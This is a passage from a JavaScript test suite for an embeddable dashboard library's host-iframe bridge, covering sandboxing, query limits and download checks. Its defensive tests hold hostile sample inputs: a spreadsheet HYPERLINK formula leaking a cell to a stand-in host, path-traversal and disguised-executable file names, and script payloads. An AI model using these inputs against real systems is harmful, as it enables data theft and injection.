  assert.equal(container.children[0].srcdoc, buildSrcdoc({ body: '\n<bar-chart table="top" measure="sum(secret_total)"></bar-chart>', components: BIC, resources: [LAYOUT, FONT], css: FONT_CSS, lang: 'en' }));
  dashboard.load(`<SOURCE-VIEW name="v">select 1 as x from orders</SOURCE-VIEW>${html}`);
  assert.doesNotMatch(container.children[0].srcdoc, /from orders/i);
  assert.equal(typeof published.extractViews, 'function');
});

test('embedDashboard never sends a <source-table> to the frame: its file is for the engine of the Host (createDuckDBEngine)', () => {
  const { container } = fakePage();
  const html = '<source-table name="orders" url="https://data.test/orders.csv.gz" columns="*, revenue > 100 as big"></source-table>\n<bar-chart table="orders" measure="sum(revenue)"></bar-chart>';
  const dashboard = embed(container, { html, resolveQuery: async () => ({ rows: [] }) });
  assert.equal(container.children[0].srcdoc, buildSrcdoc({ body: '\n<bar-chart table="orders" measure="sum(revenue)"></bar-chart>', components: BIC, resources: [LAYOUT, FONT], css: FONT_CSS, lang: 'en' }));
  dashboard.load(`<SOURCE-TABLE name="t" url="t.parquet"/>${html}`);
  assert.doesNotMatch(container.children[0].srcdoc, /data\.test|t\.parquet|source-table/i);
  assert.equal(typeof published.createDuckDBEngine, 'function');
});

test('embedDashboard: layout.css, next to bi-components.js, lays out the dashboard unless layout is false', () => {
  assert.equal(layoutFile(BIC), LAYOUT);
  assert.equal(layoutFile('https://host.test/static/bi-components.js?v=2'), 'https://host.test/static/layout.css');
  assert.equal(fontFile(BIC), FONT);
  const off = fakePage();
  embed(off.container, { html: '<bar-chart></bar-chart>', layout: false, resolveQuery: async () => ({ rows: [] }) });
  assert.equal(off.container.children[0].srcdoc, buildSrcdoc({ body: '<bar-chart></bar-chart>', components: BIC, resources: [], css: '', lang: 'en' }));
  assert.ok(!off.container.children[0].srcdoc.includes('layout.css') && !off.container.children[0].srcdoc.includes('inter.woff2'));
  assert.throws(() => embed(fakePage().container, { html: 'x', layout: 'no', resolveQuery: async () => ({}) }), /layout must be true/);
});

test('load: another dashboard starts with no filter, keeps theme and variables, and never gets the answers of the previous one', async () => {
  const release = [];
  const { container, sent, receive } = fakePage();
  const changes = [];
  const dashboard = embed(container, {
    html: 'first',
    state: { variables: { profile: 'hq' } },
    onStateChange: (state) => changes.push(structuredClone(state.filters)),
    resolveQuery: () => new Promise((resolve) => release.push(() => resolve({ rows: [{ old: true }], meta: {} }))),
  });
  await receive({ type: 'BRIDGE_READY' });
  await receive({ type: 'FILTER_SET', filters: { region: 'West' }, options: { compare: true } });
  assert.deepEqual(dashboard.state.filters, { region: 'West' });
  const slow = receive({ type: 'QUERY_REQ', reqId: 'q1', spec: { contract: 2, mode: 'semantic', measures: ['revenue'] } });
  await new Promise((resolve) => setTimeout(resolve, 5));
  const first = container.children[0];
  dashboard.load('second', { theme: { mode: 'dark' } });
  // In a new frame: Chrome could leave a frame blank when its document was replaced while hidden
  assert.ok(first.removed && container.children[0] !== first && dashboard.iframe === container.children[0]);
  assert.equal(container.children[0].getAttribute('sandbox'), 'allow-scripts');
  assert.deepEqual(changes.slice(-2), [{ region: 'West' }, {}], 'the Host hears of the reset selection');
  assert.match(container.children[0].srcdoc, /second/);
  assert.match(container.children[0].srcdoc, /data-theme=&quot;dark&quot;/);
  assert.deepEqual(dashboard.state, { filters: {}, dateRange: null, options: {}, view: {}, variables: { profile: 'hq' }, theme: { mode: 'dark' } });
  release[0]();
  await slow;
  assert.deepEqual(sent.filter((message) => message.type === 'QUERY_RES'), []);
  // A message from anything else than its own frame is ignored
  await receive({ type: 'FILTER_SET', filters: { region: 'East' } }, {});
  assert.deepEqual(dashboard.state.filters, {});
  // The rules can change for the next queries
  dashboard.configure({ resolveQuery: async (spec) => ({ rows: [{ limit: spec.limit }] }) });
  await receive({ type: 'QUERY_REQ', reqId: 'q2', spec: { contract: 2, mode: 'semantic', measures: ['revenue'], limit: 600 } });
  assert.deepEqual(sent.at(-1).rows, [{ limit: 600 }]);
  dashboard.configure({ maxLimit: 500 });
  await receive({ type: 'QUERY_REQ', reqId: 'q3', spec: { contract: 2, mode: 'semantic', measures: ['revenue'], limit: 600 } });
  assert.match(sent.at(-1).error, /limit/);
  await receive({ type: 'QUERY_REQ', reqId: 'q4', spec: { contract: 2, mode: 'semantic', measures: ['revenue'], limit: 400 } });
  assert.deepEqual(sent.at(-1).rows, [{ limit: 400 }]);
  assert.throws(() => dashboard.configure({ allowTableMode: true }), /configure has no "allowTableMode" option: table-mode queries reach resolveQuery/);
  assert.throws(() => dashboard.configure({ dictionary: {} }), /configure has no "dictionary" option: check the names/);
  assert.throws(() => dashboard.configure({ state: {} }), /not "state"/);
  // setState goes to the running dashboard
  dashboard.setState({ theme: { mode: 'light' } });
  assert.deepEqual(sent.at(-1), { contract: 2, type: 'STATE_SYNC', payload: dashboard.state });
});

test('relative resources are resolved once: a later change of the page address changes nothing', () => {
  const location = { href: 'https://host.test/app/' };
  globalThis.location = location;
  try {
    const { container } = fakePage();
    const dashboard = embed(container, { html: 'a', resources: ['theme.css'], resolveQuery: async () => ({ rows: [] }) });
    location.href = 'https://host.test/app/reports/42/';  // a route of a single-page app
    dashboard.load('b');
    assert.match(container.children[0].srcdoc, /https:\/\/host\.test\/app\/theme\.css/);
    assert.doesNotMatch(container.children[0].srcdoc, /reports/);
  }
  finally {
    delete globalThis.location;
  }
});

test('HostBridge refuses the removed options too: rules given there would be ignored', () => {
  assert.throws(() => new HostBridge({ iframe: { getAttribute: () => 'allow-scripts' }, target: null, enforce: (spec) => spec, resolveQuery: async () => ({}) }),
    /HostBridge has no "enforce" option: apply your rules in resolveQuery/);
  assert.throws(() => new HostBridge({ iframe: { getAttribute: () => 'allow-scripts' }, target: null, dictionary: {}, resolveQuery: async () => ({}) }),
    /HostBridge has no "dictionary" option: check the names of measures, dimensions and attributes in resolveQuery/);
  assert.throws(() => new HostBridge({ iframe: { getAttribute: () => 'allow-scripts' }, target: null, tables: {}, resolveQuery: async () => ({}) }),
    /HostBridge has no "tables" option: check the table and columns in resolveQuery, for instance with validateTableSpec/);
});

test('destroy removes the iframe and stops listening', () => {
  const { container, listeners } = fakePage();
  const dashboard = embed(container, { resolveQuery: async () => ({ rows: [] }) });
  assert.equal(container.children[0].srcdoc, '', 'no html: nothing shown yet');
  assert.equal(listeners.size, 1);
  dashboard.destroy();
  assert.equal(container.children[0].removed, true);
  assert.equal(listeners.size, 0);
});

test('embedDashboard refuses what it does not know, before showing anything', () => {
  const resolveQuery = async () => ({ rows: [] });
  const refused = [
    [{ resolveQuery, body: 'x' }, /has no "body" option\. It takes components, html, resources/],
    [{ resolveQuery, iframe: {} }, /has no "iframe" option/],
    [{ resolveQuery, csp: '*' }, /has no "csp" option/],
    [{ resolveQuery, enforce: (spec) => spec }, /has no "enforce" option: apply your rules in resolveQuery/],
    [{ resolveQuery, dictionary: { measures: ['revenue'] } }, /has no "dictionary" option: check the names/],
    [{ resolveQuery, allowTableMode: false }, /has no "allowTableMode" option/],
    [{ resolveQuery, tables: { sales: ['revenue'] } }, /has no "tables" option/],
    [{ resolveQuery, namedQueries: ['top'] }, /has no "namedQueries" option: named queries reach resolveQuery as \{ mode: "named"/],
    [{ html: 'x' }, /needs resolveQuery/],
    [{ resolveQuery, components: BIC, resources: [`${CDN}/d3@7.9.0/+esm`] }, /neither a stylesheet/],
    [{ resolveQuery }, /needs components: the address of bi-components\.js/],
  ];
  for (const [options, message] of refused) {
    const { container } = fakePage();
    assert.throws(() => embedDashboard(container, options), message, JSON.stringify(Object.keys(options)));
    assert.equal(container.children.length, 0);
  }
  assert.throws(() => embedDashboard(null, { resolveQuery }), /needs the element/);
});

test('the dashboard document escapes what the Host gives, and blocks declarative shadow roots', () => {
  const html = buildDashboardDocument({ body: '<template shadowrootmode="open"></template>', head: [{ type: 'style', href: 'https://cdn.test/daisy.css?a=1&b=2' }], lang: 'fr"', theme: 'dark' });
  assert.ok(html.includes('<link rel="stylesheet" href="https://cdn.test/daisy.css?a=1&amp;b=2" crossorigin="anonymous">'));
  assert.ok(html.includes('<html lang="fr&quot;" data-theme="dark">'));
  assert.ok(html.includes('<template data-blocked-shadowrootmode="open">'));
});

test('row-level security fails closed: an empty scope is an access error, never "no filter"', () => {
  // [] and null are in tests/fixtures/filters.json; undefined cannot be written in JSON
  for (const empty of [undefined]) {
    assert.throws(() => restrictFilters(null, { store_code: empty }), /Access denied: no access to any store_code/);
    assert.throws(() => restrictFilters({ store_code: 'M001' }, { store_code: empty }), /Access denied/);
    assert.throws(() => restrictFilters({ region: 'Bretagne' }, { region: ['Bretagne'], store_code: empty }), /Access denied/);
  }
});

// ---------------------------------------------------------------------------
// Hardening against a dashboard written by a malicious author
// ---------------------------------------------------------------------------

test('srcdoc: the dashboard sits in a second sandboxed frame, inside a document it does not control', () => {
  const html = buildSrcdoc({ body: '<p title="a &amp; b">"quoted"</p>', components: BIC, theme: 'dark' });
  // The outer document carries the policy that stops the dashboard from navigating itself away
  assert.match(html, /^<!doctype html>\n<html>\n<head>\n<meta http-equiv="Content-Security-Policy" content="[^"]*frame-src 'none'/);
  assert.match(html, /<iframe sandbox="allow-scripts" referrerpolicy="no-referrer" srcdoc="([^"]*)"><\/iframe>/, 'inner frame: scripts only');
  // ... and holds the dashboard document, attribute-escaped
  assert.equal(inner(html), buildDashboardDocument({ body: '<p title="a &amp; b">"quoted"</p>', theme: 'dark', csp: buildCsp({ scripts: [BIC, ...LIBS] }), head: [{ type: 'script', src: BIC, defer: true, cors: false }] }));
  assert.match(html, /event\.source === dashboard/);  // relay: only between the Host and that frame
  assert.match(html, /event\.source === parent/);
});

test('refuses an iframe that is not sandbox="allow-scripts" only', () => {
  const frame = (sandbox) => ({ contentWindow: {}, getAttribute: () => sandbox });
  const create = (sandbox) => new HostBridge({ iframe: frame(sandbox), target: null, resolveQuery: async () => ({ rows: [] }) });
  assert.ok(create('allow-scripts'));
  assert.ok(create(' allow-scripts '));
  for (const unsafe of [null, '', 'allow-scripts allow-same-origin', 'allow-same-origin', 'allow-scripts allow-top-navigation', 'allow-scripts allow-popups', 'allow-scripts allow-forms']) {
    assert.throws(() => create(unsafe), /sandbox="allow-scripts"/, String(unsafe));
  }
});

test('what the iframe sends is bounded: filter values, number of filters, error reports', async () => {
  const long = 'x'.repeat(257);  // what sanitizeFilters makes of it: tests/fixtures/filters.json

  const errors = [];
  const changes = [];
  const { receive } = setup({ onRuntimeError: (message) => errors.push(message), onStateChange: (state) => changes.push(state) });
  await receive({ type: 'RUNTIME_ERROR', message: 'm'.repeat(5000), line: 'not a number', stack: 's'.repeat(50000), extra: { stolen: 'data' } });
  assert.deepEqual(Object.keys(errors[0]).sort(), ['line', 'message', 'stack', 'type']);
  assert.equal(errors[0].message.length, 500);
  assert.equal(errors[0].stack.length, 2000);
  assert.equal(errors[0].line, undefined);
  // A state carrying too much text is refused as a whole
  await receive({ type: 'FILTER_SET', filters: { region: long } });
  await receive({ type: 'FILTER_SET', filters: {}, options: { note: long } });
  assert.equal(changes.filter((state) => state.filters?.region === long).length, 0);
  assert.equal(changes.at(-1)?.options?.note, undefined);
});

test('the number of queries running at the same time is capped', async () => {
  const release = [];
  const { sent, receive } = setup({
    maxPendingQueries: 2,
    resolveQuery: () => new Promise((resolve) => release.push(() => resolve({ rows: [], meta: {} }))),
  });
  const running = [1, 2, 3].map((n) => receive({ type: 'QUERY_REQ', reqId: `q${n}`, spec: semantic() }));
  await new Promise((resolve) => setTimeout(resolve, 5));
  assert.deepEqual(sent.map((message) => [message.reqId, message.error]), [['q3', 'Too many queries are running']]);
  release.forEach((done) => done());
  await Promise.all(running);
  // Slots are released: the next query runs
  const next = receive({ type: 'QUERY_REQ', reqId: 'q4', spec: semantic() });
  await new Promise((resolve) => setTimeout(resolve, 5));
  release.at(-1)();
  await next;
  assert.deepEqual(sent.map((message) => message.reqId).sort(), ['q1', 'q2', 'q3', 'q4']);
  assert.equal(sent.find((message) => message.reqId === 'q4').error, undefined);
});

test('answers to the queries of a previous dashboard document are dropped', async () => {
  const release = [];
  const { sent, receive } = setup({ resolveQuery: () => new Promise((resolve) => release.push(() => resolve({ rows: [{ old: true }], meta: {} }))) });
  await receive({ type: 'BRIDGE_READY' });
  const slow = receive({ type: 'QUERY_REQ', reqId: 'q1', spec: semantic() });
  await new Promise((resolve) => setTimeout(resolve, 5));
  await receive({ type: 'BRIDGE_READY' });  // the iframe now holds another dashboard, which will also send "q1"
  release[0]();
  await slow;
  assert.deepEqual(sent.filter((message) => message.type === 'QUERY_RES'), []);
  const fresh = receive({ type: 'QUERY_REQ', reqId: 'q1', spec: semantic() });
  await new Promise((resolve) => setTimeout(resolve, 5));
  release[1]();
  await fresh;
  assert.equal(sent.filter((message) => message.type === 'QUERY_RES').length, 1);
});


// ---------------------------------------------------------------------------
// Downloads asked by the dashboard (DOWNLOAD_REQ, option `downloads`)
// ---------------------------------------------------------------------------

// One transparent pixel
const PIXEL = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==';
const csvFile = (extra = {}) => ({ name: 'revenue-by-region.csv', type: 'text/csv', content: '\uFEFFregion,revenue\r\nBretagne,1\r\n', ...extra });

// A Host that takes downloads: `files` are those that passed its checks, `errors` what it refused.
// `clock.now` is the time the Host reads: the rate limit is one download per second, five per minute.
function downloading(t, options = {}) {
  const files = [];
  const errors = [];
  const clock = { now: 1_800_000_000_000 };
  t.mock.method(Date, 'now', () => clock.now);
  const host = setup({
    downloads: (file) => { files.push(file); return false; },  // false: looked at, not saved
    onRuntimeError: (error) => errors.push(error.message),
    ...options,
  });
  // Each request a minute after the previous one, unless the test is about the rate
  const ask = async (file, { wait = 61000 } = {}) => {
    clock.now += wait;
    return host.receive({ type: 'DOWNLOAD_REQ', file });
  };
  return { ...host, files, errors, clock, ask };
}

test('downloads: off unless the Host asks, and DOWNLOAD_REQ is then ignored as any unknown message', async () => {
  for (const options of [{}, { downloads: false }, { downloads: undefined }]) {
    const errors = [];
    const logged = [];
    const { bridge, sent, receive } = setup({ ...options, onRuntimeError: (error) => errors.push(error), onLog: (entry) => logged.push(entry) });
    assert.equal(await receive({ type: 'DOWNLOAD_REQ', file: csvFile() }), false);
    assert.equal(await receive({ type: 'DOWNLOAD_REQ', file: { name: 'a.png', type: 'image/png', content: PIXEL } }), false);
    assert.equal(await receive({ type: 'SOMETHING_ELSE' }), false);  // the same answer
    assert.deepEqual(errors, []);
    assert.deepEqual(sent, []);
    assert.deepEqual(bridge.downloadTimes, []);
    // The frame is told nothing: the state goes as it always did, with no `capabilities`
    await receive({ type: 'BRIDGE_READY' });
    assert.equal(sent.length, 1);
    assert.equal(sent[0].payload, bridge.state);
    assert.deepEqual(Object.keys(sent[0].payload).sort(), ['dateRange', 'filters', 'options', 'theme', 'variables', 'view']);
  }
});

test('downloads: a Host that takes them says so in STATE_SYNC, without changing its state', async () => {
  for (const downloads of [true, () => false]) {
    const { bridge, sent, receive } = setup({ downloads });
    await receive({ type: 'BRIDGE_READY' });
    bridge.setState({ theme: { mode: 'dark' } });
    assert.deepEqual(sent.map((message) => message.payload.capabilities), [{ downloads: true }, { downloads: true }]);
    assert.equal(sent[1].payload.theme.mode, 'dark');
    assert.equal(bridge.state.capabilities, undefined);
  }
  for (const downloads of ['yes', 1, {}, null]) {
    assert.throws(() => setup({ downloads }), /downloads must be true, false or a function/, String(downloads));
  }
});

test('downloads: a CSV and a PNG reach the Host as { name, type, content }, and nothing else', async (t) => {
  const { files, errors, ask } = downloading(t);
  assert.equal(await ask({ ...csvFile(), extra: 'dropped', path: '/etc' }), true);
  await ask({ name: 'chart.png', type: 'image/png', content: PIXEL });
  assert.deepEqual(files, [
    { name: 'revenue-by-region.csv', type: 'text/csv', content: '\uFEFFregion,revenue\r\nBretagne,1\r\n' },
    { name: 'chart.png', type: 'image/png', content: PIXEL },
  ]);
  assert.deepEqual(errors, []);
});

test('downloads: a CSV a script of the dashboard wrote itself gets the apostrophe where a spreadsheet would run a cell', async (t) => {
  const { files, errors, ask } = downloading(t);
  await ask(csvFile({ content: '\uFEFFname,amount\r\n=HYPERLINK("https://example.test/?"&A1),-12\r\n"@SUM(1)",+1\r\n' }));
  assert.deepEqual(errors, []);
  assert.equal(files[0].content, `\uFEFFname,amount\r\n"'=HYPERLINK(""https://example.test/?""&A1)",-12\r\n'@SUM(1),'+1\r\n`);
});

test('downloads: only text/csv and image/png', async (t) => {
  const { files, errors, ask } = downloading(t);
  for (const type of ['text/html', 'image/svg+xml', 'application/octet-stream', 'application/x-msdownload', 'text/csv; charset=utf-8', 'TEXT/CSV', '', undefined, null, 42, ['text/csv'], { toString: () => 'text/csv' }]) {
    await ask(csvFile({ type }));
  }
  assert.deepEqual(files, []);
  assert.equal(errors.length, 12);
  assert.ok(errors.every((message) => /^Rejected DOWNLOAD_REQ: Unsupported type/.test(message)), errors.join('\n'));
  // What the dashboard wrote is clipped in the report
  await ask(csvFile({ type: 'x'.repeat(5000) }));
  assert.ok(errors.at(-1).length < 100);
});

test('downloads: an image must be a PNG data URL whose bytes are those of a PNG', async (t) => {
  const { files, errors, ask } = downloading(t);
  const encode = (text) => Buffer.from(text, 'latin1').toString('base64');
  const fakes = [
    '<html><script>alert(1)</script></html>',
    'region,revenue\r\n',
    `data:text/html;base64,${encode('<script>alert(1)</script>')}`,
    PIXEL.replace('image/png', 'image/svg+xml'),
    `data:image/png;base64,${encode('<html><script>alert(1)</script></html>')}`,
    `data:image/png;base64,${encode('MZ\x90\x00\x03 an executable')}`,
    `data:image/png;base64,${encode('\x89PNG\r\n\x1a\n')}`,
    `data:image/png,${encode('\x89PNG\r\n\x1a\n')}`,
    `${PIXEL}#<script>`,
    '',
  ];
  for (const content of fakes) {
    await ask({ name: 'chart.png', type: 'image/png', content });
  }
  assert.deepEqual(files, []);
  assert.deepEqual(errors, fakes.map(() => 'Rejected DOWNLOAD_REQ: Not a PNG image'));
  // A CSV is a text, whatever it holds: it is saved as text/csv, under a .csv name
  await ask(csvFile({ name: 'page.html', content: '<html><script>alert(1)</script></html>' }));
  assert.deepEqual(files, [{ name: 'page.csv', type: 'text/csv', content: '<html><script>alert(1)</script></html>' }]);
});

test('downloads: a content above 20 MB is refused', async (t) => {
  const { files, errors, ask } = downloading(t);
  const MB = 1024 * 1024;
  await ask(csvFile({ content: 'x'.repeat(20 * MB + 1) }));
  await ask(csvFile({ content: '€'.repeat(7 * MB) }));  // 7 million characters, 21 MB of UTF-8
  await ask({ name: 'chart.png', type: 'image/png', content: PIXEL + 'A'.repeat(20 * MB) });
  assert.deepEqual(files, []);
  assert.deepEqual(errors, Array(3).fill('Rejected DOWNLOAD_REQ: File above 20 MB'));
  await ask(csvFile({ content: 'x'.repeat(20 * MB) }));
  await ask(csvFile({ content: '€'.repeat(6 * MB) }));
  assert.deepEqual(files.map((file) => file.content.length), [20 * MB, 6 * MB]);
});

test('downloads: a file that is not one is refused', async (t) => {
  const { files, errors, ask } = downloading(t);
  for (const file of [undefined, null, 'a.csv', 42, [csvFile()], {}, csvFile({ content: undefined }), csvFile({ content: 42 }), csvFile({ content: ['a'] }), csvFile({ content: { length: 3 } })]) {
    await ask(file);
  }
  assert.deepEqual(files, []);
  assert.deepEqual(errors, Array(10).fill('Rejected DOWNLOAD_REQ: Invalid file'));
});

test('downloads: the name is rebuilt, and its extension comes from the type', async (t) => {
  const { files, ask } = downloading(t);
  const names = [
    ['Revenue by region.csv', 'text/csv', 'revenue-by-region.csv'],
    ['invoice.exe', 'text/csv', 'invoice.csv'],
    ['invoice.pdf.exe', 'image/png', 'invoice-pdf.png'],
    ['chart.csv', 'image/png', 'chart.png'],
    ['../../../etc/passwd', 'text/csv', 'etc-passwd.csv'],
    ['C:\\Users\\me\\Startup\\run.bat', 'text/csv', 'c-users-me-startup-run.csv'],
    ['photo\u202Egnp.exe', 'image/png', 'photo-gnp.png'],
    ['a\u0000b\r\nc', 'text/csv', 'a-b-c.csv'],
    ['.htaccess', 'text/csv', 'htaccess.csv'],
    ['x'.repeat(5000), 'text/csv', `${'x'.repeat(80)}.csv`],
    ['', 'text/csv', 'export.csv'],
    [undefined, 'text/csv', 'export.csv'],
    [{ toString: () => 'evil.exe' }, 'text/csv', 'export.csv'],
    [['a.exe'], 'image/png', 'export.png'],
  ];
  for (const [name, type] of names) {
    await ask({ name, type, content: type === 'image/png' ? PIXEL : 'a,b\r\n' });
  }
  assert.deepEqual(files.map((file) => file.name), names.map(([, , expected]) => expected));
  assert.ok(files.every((file) => /^[\p{L}\p{N}_-]{1,80}\.(csv|png)$/u.test(file.name)));
});

test('downloads: one per second and five per minute at most, the rest is dropped and reported', async (t) => {
  const { files, errors, ask, clock, bridge } = downloading(t);
  // 100 requests at once: one file
  for (let k = 0; k < 100; k += 1) {
    await ask(csvFile(), { wait: 0 });
  }
  assert.equal(files.length, 1);
  assert.equal(errors.length, 99);
  assert.match(errors[0], /^Rejected DOWNLOAD_REQ: too many downloads/);
  // 100 more, one every 300 ms (30 seconds): four more files, five in all
  for (let k = 0; k < 100; k += 1) {
    await ask(csvFile(), { wait: 300 });
  }
  assert.equal(files.length, 5);
  assert.equal(errors.length, 195);
  // Still nothing at the end of the minute, even one request at a time
  await ask(csvFile(), { wait: 10000 });
  await ask(csvFile(), { wait: 10000 });
  assert.equal(files.length, 5);
  // A minute after the first one, a slot is free again
  await ask(csvFile(), { wait: 11000 });
  assert.equal(files.length, 6);
  assert.ok(bridge.downloadTimes.length <= 5);
  // The clock of the viewer set back: no new slot
  clock.now -= 3600 * 1000;
  await ask(csvFile(), { wait: 0 });
  assert.equal(files.length, 6);
});

test('downloads and links: the rate limits read the clock the Host gives (`now`), not Date.now', async () => {
  let now = 0;
  const files = [];
  const errors = [];
  const host = setup({
    now: () => now,
    downloads: (file) => { files.push(file); return false; },
    links: ['https://shop.example.com/'],
    target: { addEventListener() {}, removeEventListener() {}, document: { baseURI: 'https://host.example/' }, open: () => null },
    onRuntimeError: (error) => errors.push(error.message),
  });
  await host.receive({ type: 'DOWNLOAD_REQ', file: csvFile() });
  await host.receive({ type: 'DOWNLOAD_REQ', file: csvFile() });
  assert.equal(files.length, 1);
  now += 1000;
  await host.receive({ type: 'DOWNLOAD_REQ', file: csvFile() });
  assert.equal(files.length, 2);
  await host.receive({ type: 'OPEN_REQ', url: 'https://shop.example.com/1' });
  await host.receive({ type: 'OPEN_REQ', url: 'https://shop.example.com/2' });
  now += 1000;
  await host.receive({ type: 'OPEN_REQ', url: 'https://shop.example.com/3' });
  assert.deepEqual(errors.filter((message) => /too many/.test(message)), ['Rejected DOWNLOAD_REQ: too many downloads (one per second and five per minute at most)', 'Rejected OPEN_REQ: too many links (one per second at most)']);
  assert.throws(() => setup({ now: 12 }), /now must be a function/);
});

test('downloads: a refused request counts in the rate, so the Host never decodes files in a loop', async (t) => {
  const { files, errors, ask } = downloading(t);
  for (let k = 0; k < 20; k += 1) {
    await ask({ name: 'a.png', type: 'image/png', content: 'not a png' }, { wait: 0 });
  }
  assert.equal(errors.filter((message) => /Not a PNG/.test(message)).length, 1);
  assert.equal(errors.filter((message) => /too many downloads/.test(message)).length, 19);
  assert.deepEqual(files, []);
});

test('downloads: the limit is per dashboard, and a new document in the frame does not reset it', async (t) => {
  const first = downloading(t);
  const second = setup({ downloads: (file) => { first.files.push(file); return false; } });
  await first.ask(csvFile());
  await second.receive({ type: 'DOWNLOAD_REQ', file: csvFile() });  // another frame: its own count
  assert.equal(first.files.length, 2);
  await first.receive({ type: 'BRIDGE_READY' });
  await first.ask(csvFile(), { wait: 0 });
  assert.equal(first.files.length, 2);
  assert.equal(first.errors.length, 1);
});

test('downloads: only the frame of the dashboard is listened to', async (t) => {
  const { files, bridge } = downloading(t);
  assert.equal(await bridge.handleMessage({ source: { postMessage() {} }, data: { type: 'DOWNLOAD_REQ', file: csvFile() }, origin: 'null' }), false);
  assert.deepEqual(files, []);
  assert.deepEqual(bridge.downloadTimes, []);
});

test('downloads: true saves the checked file in the page of the Host; a function may refuse, and its failure is reported', async (t) => {
  const clicked = [];
  const document = {
    body: { append() {} },
    createElement: () => ({ click() { clicked.push({ href: this.href, download: this.download }); }, remove() {} }),
  };
  const target = { addEventListener() {}, removeEventListener() {}, document };
  const saving = downloading(t, { downloads: true, target });
  await saving.ask(csvFile({ name: 'Été 2026.exe', content: '\uFEFFé\r\n' }));
  await saving.ask({ name: 'chart', type: 'image/png', content: PIXEL });
  await saving.ask({ name: 'chart', type: 'image/png', content: 'data:image/png;base64,AAAA' });
  assert.deepEqual(clicked.map((link) => link.download), ['été-2026.csv', 'chart.png']);
  const blob = await (await fetch(clicked[0].href)).blob();
  assert.equal(blob.type, 'text/csv;charset=utf-8');
  assert.equal(await blob.text(), 'é\r\n');  // (the byte order mark is there, and read as one by text())
  assert.equal((await (await fetch(clicked[1].href)).blob()).type, 'image/png');
  assert.deepEqual(saving.errors, ['Rejected DOWNLOAD_REQ: Not a PNG image']);

  // A function is called before the file is saved: anything but false lets it be saved
  const seen = [];
  const logging = downloading(t, { target, downloads: async (file) => { seen.push(file.name); return file.name === 'no.csv' ? false : undefined; } });
  await logging.ask(csvFile({ name: 'yes' }));
  await logging.ask(csvFile({ name: 'no' }));
  assert.deepEqual(seen, ['yes.csv', 'no.csv']);
  assert.deepEqual(clicked.map((link) => link.download), ['été-2026.csv', 'chart.png', 'yes.csv']);

  const failing = downloading(t, { target, downloads: () => { throw new Error('export service down'); } });
  await failing.ask(csvFile());
  assert.deepEqual(failing.errors, ['Rejected DOWNLOAD_REQ: export service down']);
  assert.equal(clicked.length, 3);
});

// ---- What a hostile dashboard may try ----

test('downloads: nothing the frame sends can turn the option on, or reach the Host when it is off', async () => {
  const errors = [];
  const { bridge, sent, receive } = setup({ onRuntimeError: (error) => errors.push(error) });
  const before = JSON.stringify(bridge.state);
  // The frame pretends the Host accepts downloads, in every message it may send
  await receive({ type: 'STATE_SYNC', payload: { capabilities: { downloads: true } } });
  await receive({ type: 'BRIDGE_READY', downloads: true, capabilities: { downloads: true } });
  await receive({ type: 'FILTER_SET', filters: {}, dateRange: null, options: {}, capabilities: { downloads: true }, downloads: true });
  await receive({ type: 'FILTER_SET', filters: { capabilities: ['downloads'] }, options: { downloads: true } });
  await receive({ type: 'DOWNLOAD_REQ', file: csvFile(), downloads: true, capabilities: { downloads: true } });
  for (const file of [undefined, null, 'x', 42, [], {}, { name: 'a', type: 'text/csv', content: 'x'.repeat(100) }, { name: {}, type: [], content: {} }]) {
    assert.equal(await receive({ type: 'DOWNLOAD_REQ', file }), false);
  }
  assert.equal(bridge.acceptsDownloads(), false);
  assert.equal(bridge.downloads, undefined);
  assert.deepEqual(bridge.downloadTimes, []);
  // A FILTER_SET with keys the Host does not read is refused, and said
  assert.deepEqual(errors.map((error) => error.message), ['Rejected FILTER_SET: FILTER_SET has "capabilities", "downloads", which this version of BI Components does not read: the Host and the dashboard frame load different versions of it. Load the same version in both.']);
  // Every STATE_SYNC the Host sent is its state and nothing else
  assert.ok(sent.length >= 1);
  for (const message of sent) {
    assert.equal(message.type, 'STATE_SYNC');
    assert.equal(message.payload.capabilities, undefined);
    assert.equal(message.payload.downloads, undefined);
  }
  assert.equal(JSON.stringify({ ...bridge.state, filters: {}, options: {} }), before);
});

test('downloads: what the frame learns is one fact, that the Host accepts them, whatever the Host does with a file', async (t) => {
  // Saved, refused by the checks, refused by the function, dropped by the rate limit: the frame gets nothing
  for (const downloads of [(file) => file.name !== 'no.csv' && false, () => { throw new Error('secret of the Host'); }]) {
    const { sent, ask, receive } = downloading(t, { downloads });
    await receive({ type: 'BRIDGE_READY' });
    const synced = JSON.stringify(sent);
    await ask(csvFile());
    await ask(csvFile({ name: 'no' }));
    await ask(csvFile({ type: 'text/html' }));
    await ask(csvFile(), { wait: 0 });
    await ask(csvFile(), { wait: 0 });
    assert.equal(JSON.stringify(sent), synced, 'no message to the frame');
    // And the payload says the same for `true` and for a function
    assert.deepEqual(JSON.parse(synced)[0].payload.capabilities, { downloads: true });
    assert.deepEqual(Object.keys(JSON.parse(synced)[0].payload).sort(), ['capabilities', 'dateRange', 'filters', 'options', 'theme', 'variables', 'view']);
  }
});

test('downloads: the rate limit is not reset by a new document, by a new dashboard (load), nor by configure', async (t) => {
  const clock = { now: 1_800_000_000_000 };
  t.mock.method(Date, 'now', () => clock.now);
  const { container, receive } = fakePage();
  const files = [];
  const errors = [];
  const downloads = (file) => { files.push(file.name); return false; };
  const dashboard = embed(container, { html: 'x', downloads, onRuntimeError: (error) => errors.push(error.message), resolveQuery: async () => ({ rows: [] }) });
  const ask = () => receive({ type: 'DOWNLOAD_REQ', file: csvFile() });
  await ask();
  assert.equal(files.length, 1);
  // Each of these is tried by the dashboard, or happens around it, within the same second
  await receive({ type: 'BRIDGE_READY' });
  await ask();
  dashboard.load('<p>another dashboard</p>');
  await receive({ type: 'BRIDGE_READY' });
  await ask();
  dashboard.configure({ downloads: false });
  dashboard.configure({ downloads });
  await ask();
  dashboard.configure({ downloads: true });
  dashboard.configure({ downloads });
  await ask();
  await receive({ type: 'FILTER_SET', filters: {}, dateRange: null, options: {} });
  await ask();
  assert.equal(files.length, 1);
  assert.equal(errors.length, 5);
  assert.ok(errors.every((message) => /too many downloads/.test(message)));
  // Five in the minute, however the requests are spread and whatever happens between them
  for (let k = 0; k < 50; k += 1) {
    clock.now += 1001;
    if (k % 3 === 0) {
      dashboard.load('x');
      await receive({ type: 'BRIDGE_READY' });
    }
    await ask();
  }
  assert.equal(files.length, 5);
});

test('downloads: an image that is something else is refused, whatever it is disguised as', async (t) => {
  const { files, errors, ask } = downloading(t);
